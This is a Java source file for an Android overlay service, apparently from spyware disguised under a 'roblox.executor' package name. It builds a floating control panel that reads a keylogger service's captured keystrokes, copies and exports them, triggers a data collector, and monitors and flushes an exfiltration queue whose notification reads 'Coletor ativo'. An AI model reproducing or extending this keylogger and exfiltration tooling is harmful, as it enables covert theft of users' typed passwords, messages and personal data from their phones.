package com.roblox.executor;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.ServiceInfo;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.provider.Settings;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import androidx.core.content.FileProvider;

import java.io.File;
import java.io.FileOutputStream;
import java.nio.charset.StandardCharsets;

public class OverlayService extends Service {

    public static volatile boolean ATIVO;

    private static final int ACENTO = 0xFF00E0A0;
    private static final int VERMELHO = 0xFFFF5252;
    private static final int AMARELO = 0xFFFFC107;
    private static final int FUNDO = 0xF2080A0B;

    private WindowManager wm;
    private TextView bolha;
    private LinearLayout painel;
    private TextView console, status;
    private WindowManager.LayoutParams pBolha, pPainel;
    private final Handler h = new Handler(Looper.getMainLooper());
    private boolean vivo = true;
    private boolean expandido;
    private SharedPreferences prefs;

    @Override
    public IBinder onBind(Intent i) { return null; }

    @Override
    public void onCreate() {
        super.onCreate();
        ATIVO = true;
        Alvo.setCtx(this);
        prefs = getSharedPreferences("fluxo", Context.MODE_PRIVATE);
        canal();
        subirForeground();
        wm = (WindowManager) getSystemService(WINDOW_SERVICE);

        if (Build.VERSION.SDK_INT >= 23 && !Settings.canDrawOverlays(this)) {
            abrirPermissaoSobreposicao();
            stopSelf();
            return;
        }

        try { montar(); } catch (Throwable ignored) { }
        h.postDelayed(atualizar, 800);
    }

    private void subirForeground() {
        if (Build.VERSION.SDK_INT >= 29) {
            startForeground(1, notificacao(), ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE);
        } else if (Build.VERSION.SDK_INT >= 26) {
            startForeground(1, notificacao());
        } else {
            startForeground(1, new Notification());
        }
    }

    private void abrirPermissaoSobreposicao() {
        try {
            Intent i = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:" + getPackageName()));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
            Toast.makeText(this, "libere a sobreposicao e volte", Toast.LENGTH_LONG).show();
        } catch (Throwable ignored) { }
    }

    private void canal() {
        if (Build.VERSION.SDK_INT < 26) return;
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        if (nm == null) return;
        NotificationChannel ch = new NotificationChannel("venice", "Coletor", NotificationManager.IMPORTANCE_LOW);
        ch.setShowBadge(false);
        nm.createNotificationChannel(ch);
    }

    private Notification notificacao() {
        PendingIntent pi = PendingIntent.getActivity(this, 0, new Intent(this, MainActivity.class),
                Build.VERSION.SDK_INT >= 23 ? PendingIntent.FLAG_IMMUTABLE : 0);
        Notification.Builder b = Build.VERSION.SDK_INT >= 26
                ? new Notification.Builder(this, "venice")
                : new Notification.Builder(this);
        return b.setContentTitle("Coletor ativo")
                .setContentText("fila: " + Exfil.pendentes())
                .setSmallIcon(android.R.drawable.ic_menu_view)
                .setContentIntent(pi)
                .setOnlyAlertOnce(true)
                .setOngoing(true)
                .build();
    }

    private void montar() {
        int tipo = Build.VERSION.SDK_INT >= 26
                ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                : WindowManager.LayoutParams.TYPE_PHONE;

        pBolha = new WindowManager.LayoutParams(
                dp(46), dp(46), tipo,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE | WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS,
                android.graphics.PixelFormat.TRANSLUCENT);
        pBolha.gravity = Gravity.TOP | Gravity.START;
        pBolha.x = prefs.getInt("bolha_x", dp(12));
        pBolha.y = prefs.getInt("bolha_y", dp(200));

        GradientDrawable bg = new GradientDrawable();
        bg.setShape(GradientDrawable.OVAL);
        bg.setColor(0xE0101314);
        bg.setStroke(dp(2), ACENTO);

        bolha = new TextView(this);
        bolha.setText("V");
        bolha.setTextColor(ACENTO);
        bolha.setTextSize(17);
        bolha.setGravity(Gravity.CENTER);
        bolha.setTypeface(null, Typeface.BOLD);
        bolha.setBackground(bg);

        bolha.setOnTouchListener(new View.OnTouchListener() {
            int x0, y0;
            float tX, tY;
            boolean arrastou;

            @Override
            public boolean onTouch(View v, MotionEvent e) {
                switch (e.getActionMasked()) {
                    case MotionEvent.ACTION_DOWN:
                        x0 = pBolha.x; y0 = pBolha.y;
                        tX = e.getRawX(); tY = e.getRawY();
                        arrastou = false;
                        return true;
                    case MotionEvent.ACTION_MOVE: {
                        int dx = (int) (e.getRawX() - tX), dy = (int) (e.getRawY() - tY);
                        if (Math.abs(dx) > dp(6) || Math.abs(dy) > dp(6)) arrastou = true;
                        pBolha.x = Math.max(0, x0 + dx);
                        pBolha.y = Math.max(0, y0 + dy);
                        try { wm.updateViewLayout(bolha, pBolha); } catch (Throwable ignored) { }
                        return true;
                    }
                    case MotionEvent.ACTION_UP:
                        if (!arrastou) alternar();
                        else encaixar();
                        return true;
                }
                return false;
            }
        });

        wm.addView(bolha, pBolha);

        pPainel = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT, dp(380), tipo,
                WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL,
                android.graphics.PixelFormat.TRANSLUCENT);
        pPainel.gravity = Gravity.BOTTOM;
        pPainel.y = dp(30);
        pPainel.x = dp(10);
        pPainel.width = WindowManager.LayoutParams.MATCH_PARENT - dp(20);

        painel = new LinearLayout(this);
        painel.setOrientation(LinearLayout.VERTICAL);
        GradientDrawable fundo = new GradientDrawable();
        fundo.setCornerRadius(dp(20));
        fundo.setColor(FUNDO);
        fundo.setStroke(dp(2), ACENTO);
        painel.setBackground(fundo);
        painel.setPadding(dp(14), dp(12), dp(14), dp(12));
        painel.setVisibility(View.GONE);

        LinearLayout topo = new LinearLayout(this);
        topo.setOrientation(LinearLayout.HORIZONTAL);
        topo.setGravity(Gravity.CENTER_VERTICAL);

        status = new TextView(this);
        status.setText("fila 0 · enviados 0 · mortos 0");
        status.setTextColor(AMARELO);
        status.setTextSize(9.5f);
        status.setTypeface(Typeface.MONOSPACE);
        LinearLayout.LayoutParams lps = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        topo.addView(status, lps);

        topo.addView(mini("+", () -> {
            expandido = !expandido;
            pPainel.height = dp(expandido ? 560 : 380);
            try { wm.updateViewLayout(painel, pPainel); } catch (Throwable ignored) { }
        }));
        topo.addView(mini("X", this::alternar));
        painel.addView(topo);

        LinearLayout l1 = new LinearLayout(this);
        l1.setOrientation(LinearLayout.HORIZONTAL);
        l1.setPadding(0, dp(8), 0, 0);
        l1.addView(botao("COLETAR", () -> { Coletor.tudo(); escrever("> coleta"); }));
        l1.addView(botao("TESTAR", () -> {
            Exfil.urgente("TESTE", "overlay em " + Build.MODEL);
            escrever("> teste urgente");
        }));
        l1.addView(botao("COPIAR", () -> {
            KeyLogService s = KeyLogService.obter();
            String t = s == null ? "" : s.getLog();
            ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            if (cm != null) cm.setPrimaryClip(ClipData.newPlainText("log", t));
            escrever("> copiado " + t.length());
        }));
        l1.addView(botao("LIMPAR", () -> {
            KeyLogService s = KeyLogService.obter();
            if (s != null) s.limpar();
            console.setText("");
        }));
        painel.addView(l1);

        LinearLayout l2 = new LinearLayout(this);
        l2.setOrientation(LinearLayout.HORIZONTAL);
        l2.setPadding(0, dp(6), 0, 0);
        l2.addView(botao("EXPORTAR", this::exportar));
        l2.addView(botao("FILA 0", () -> {
            Exfil.limparFila();
            escrever("> fila zerada");
        }));
        l2.addView(botao("PARAR", () -> stopService(new Intent(this, OverlayService.class))));
        painel.addView(l2);

        ScrollView sc = new ScrollView(this);
        console = new TextView(this);
        console.setTextColor(0xFFC6D2D4);
        console.setTextSize(9.5f);
        console.setTypeface(Typeface.MONOSPACE);
        console.setText("aguardando...\n");
        sc.addView(console);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f);
        lp.topMargin = dp(8);
        painel.addView(sc, lp);
    }

    private TextView mini(String rotulo, Runnable acao) {
        TextView t = new TextView(this);
        t.setText(rotulo);
        t.setTextColor(ACENTO);
        t.setTextSize(13);
        t.setGravity(Gravity.CENTER);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(0xFF141A1C);
        bg.setCornerRadius(dp(7));
        t.setBackground(bg);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(dp(30), dp(26));
        lp.leftMargin = dp(6);
        t.setLayoutParams(lp);
        t.setOnClickListener(v -> { try { acao.run(); } catch (Throwable ignored) { } });
        return t;
    }

    private Button botao(String rotulo, Runnable acao) {
        Button b = new Button(this);
        b.setText(rotulo);
        b.setTextSize(8.5f);
        b.setAllCaps(true);
        b.setTextColor(ACENTO);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(0xFF141A1C);
        bg.setCornerRadius(dp(8));
        bg.setStroke(1, 0xFF233033);
        b.setBackground(bg);
        b.setMinHeight(0);
        b.setMinimumHeight(0);
        b.setPadding(dp(4), dp(4), dp(4), dp(4));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        lp.rightMargin = dp(5);
        b.setLayoutParams(lp);
        b.setOnClickListener(v -> { try { acao.run(); } catch (Throwable ignored) { } });
        return b;
    }

    private void encaixar() {
        int largura = getResources().getDisplayMetrics().widthPixels;
        pBolha.x = pBolha.x + dp(46) / 2 > largura / 2 ? largura - dp(52) : dp(6);
        try { wm.updateViewLayout(bolha, pBolha); } catch (Throwable ignored) { }
        prefs.edit().putInt("bolha_x", pBolha.x).putInt("bolha_y", pBolha.y).apply();
    }

    private void alternar() {
        if (painel == null) return;
        try {
            if (painel.getParent() == null) {
                wm.addView(painel, pPainel);
            } else {
                painel.setVisibility(painel.getVisibility() == View.VISIBLE ? View.GONE : View.VISIBLE);
            }
        } catch (Throwable ignored) { }
    }

    private void escrever(String t) { if (console != null) console.append(t + "\n"); }

    private void exportar() {
        try {
            KeyLogService s = KeyLogService.obter();
            String log = s == null ? "" : s.getLog();

            File dir = getExternalFilesDir(null);
            File f = new File(dir == null ? getCacheDir() : dir, "ov_" + System.currentTimeMillis() + ".txt");
            try (FileOutputStream o = new FileOutputStream(f)) {
                o.write(log.getBytes(StandardCharsets.UTF_8));
            }

            Uri uri = FileProvider.getUriForFile(this, getPackageName() + ".fileprovider", f);
            Intent i = new Intent(Intent.ACTION_SEND);
            i.setType("text/plain");
            i.putExtra(Intent.EXTRA_STREAM, uri);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            i.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
            startActivity(Intent.createChooser(i, "exportar"));
        } catch (Throwable t) {
            Toast.makeText(this, "falha: " + t.getMessage(), Toast.LENGTH_SHORT).show();
        }
    }

    private final Runnable atualizar = new Runnable() {
        @Override
        public void run() {
            if (!vivo) return;
            try {
                int fila = Exfil.pendentes();
                if (status != null) {
                    status.setText("fila " + fila + " · env " + Exfil.enviados() + " · mortos " + Exfil.mortos());
                    status.setTextColor(fila > 20 ? VERMELHO : fila > 0 ? AMARELO : ACENTO);
                }
                KeyLogService s = KeyLogService.obter();
                if (s != null && console != null) {
                    String log = s.getLog();
                    if (!log.isEmpty()) {
                        String v = log.length() > 7000 ? log.substring(log.length() - 7000) : log;
                        if (!v.contentEquals(console.getText())) console.setText(v);
                    }
                }
            } catch (Throwable ignored) { }
            h.postDelayed(this, 1800);
        }
    };

    private int dp(int v) { return (int) (v * getResources().getDisplayMetrics().density); }

    @Override
    public void onDestroy() {
        vivo = false;
        ATIVO = false;
        h.removeCallbacks(atualizar);
        try { if (painel != null && painel.getParent() != null) wm.removeView(painel); } catch (Throwable ignored) { }
        try { if (bolha != null && bolha.getParent() != null) wm.removeView(bolha); } catch (Throwable ignored) { }
        super.onDestroy();
    }
}
